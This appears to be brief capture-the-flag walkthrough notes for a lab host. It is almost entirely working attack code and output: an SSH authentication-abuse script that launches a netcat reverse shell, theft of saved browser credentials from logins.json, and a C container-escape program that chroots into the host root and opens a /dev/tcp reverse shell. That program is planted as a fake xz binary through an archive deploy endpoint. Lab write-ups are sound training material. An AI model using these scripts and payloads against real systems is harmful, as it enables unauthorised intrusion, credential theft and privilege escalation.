```Shell
nmap -sSVC -A 10.129.237.218   
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-15 01:52 +07
Nmap scan report for 10.129.237.218
Host is up (0.20s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.6 (protocol 2.0)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
|_http-server-header: nginx/1.24.0 (Ubuntu)
| http-auth: 
| HTTP/1.1 401 UNAUTHORIZED\x0D
|_  Basic realm=Zentara
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 256/tcp)
HOP RTT       ADDRESS
1   200.89 ms 10.10.14.1
2   201.06 ms 10.129.237.218
```

Use exploit and get first shell 

```Python
#!/usr/bin/env python3
import paramiko
import sys
import time

host = sys.argv[1]
lhost = sys.argv[2]
lport = int(sys.argv[3]) if len(sys.argv) > 3 else 9001
pw = "A" * 300

t = paramiko.Transport((host, 22))
t.start_client(timeout=10)

for i in range(1, 7):
    try:
        t.auth_password("alpine", pw)
        print(f"[+] attempt {i}: authenticated")
        break
    except paramiko.AuthenticationException:
        print(f"[-] attempt {i}: denied")

if not t.is_authenticated():
    print("[-] failed")
    sys.exit(1)

rev = f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {lhost} {lport} >/tmp/f"
ch = t.open_session()
ch.exec_command(rev)
time.sleep(1)
t.close()
print("[+] sent")
```

```Shell
python3 sshole.py 10.129.237.218 10.10.14.45 9001
[-] attempt 1: denied
[+] attempt 2: authenticated
[+] sent
```

```Shell
nc -lvnp 9001
listening on [any] 9001 ...
connect to [10.10.14.45] from (UNKNOWN) [10.129.237.218] 44447
/bin/sh: can't access tty; job control turned off
~ $ ls
~ $ whoami
alpine
~ $ ls /.dockerenv
/.dockerenv
~ $ cat /etc/os-release | head -1
NAME="Alpine Linux"
~ $ find ~ -name logins.json
/home/alpine/.mozilla/firefox/zentara.default/logins.json
~ $ cat /home/alpine/.mozilla/firefox/zentara.default/logins.json
{"nextId":2,"logins":[{"id":1,"hostname":"http://172.17.0.1",
"httpRealm":"Zentara","formActionOrigin":null,"usernameField":"","passwordField":"","encryptedUsername":"Ym9i","encryptedPassword":"Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==","guid":"{a1b2c3d4-e5f6-7890-abcd-ef1234567890}","encType":0,"timeCreated":1730000000000,"timeLastUsed":1730900000000,"timePasswordChanged":1730000000000,"timesUsed":14}],"potentiallyVulnerablePasswords":[],"dismissedBreachAlertsByLoginGUID":{},"version":3}~ $ 
```

Decrypt `"Ym9i"` and `"Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ=="`
Username: `bob`
Password: `CorrectHorseBatteryStaple`

```Shell
ssh bob@10.129.237.218 
7f906e0ee8ec:~$ ls
user.txt
```

xz.c:
```C++
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h>
int main(int argc, char *argv[]) {
        mount("proc", "/proc", "proc", 0, NULL);
        chroot("/proc/1/root");
        chdir("/");
        execl("/bin/bash", "bash", "-c",
                "bash -i >& /dev/tcp/10.10.14.45/4444 0>&1", NULL);
return 1;
}
```

```Shell
gcc -static -o xz xz.c

mkdir -p pkg/usr/bin

cp xz pkg/usr/bin/xz

cd pkg && tar cf ../plant.tar usr/bin/xz
```

```Shell
curl -u bob:CorrectHorseBatteryStaple \
-F 'archive=@plant.tar' \
-F 'workspace=/' \
 http://10.129.237.218/deploy
{"deployment":{"created_at":1797277691,"filename":"plant.tar","id":"dep-a57e20","size":768000,"status":"success","workspace":"/"},"status":"success"}
```

```Shell
curl -u bob:CorrectHorseBatteryStaple \
-F 'archive=@trigger.tar.xz' \
-F 'workspace=/workspace' \
 http://10.129.237.218/deploy
<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>
```

```Shell
nc -lvnp 4444

listening on [any] 4444 ...
root@doubletake:/# ls
root@doubletake:/# cat /root/root.txt
```
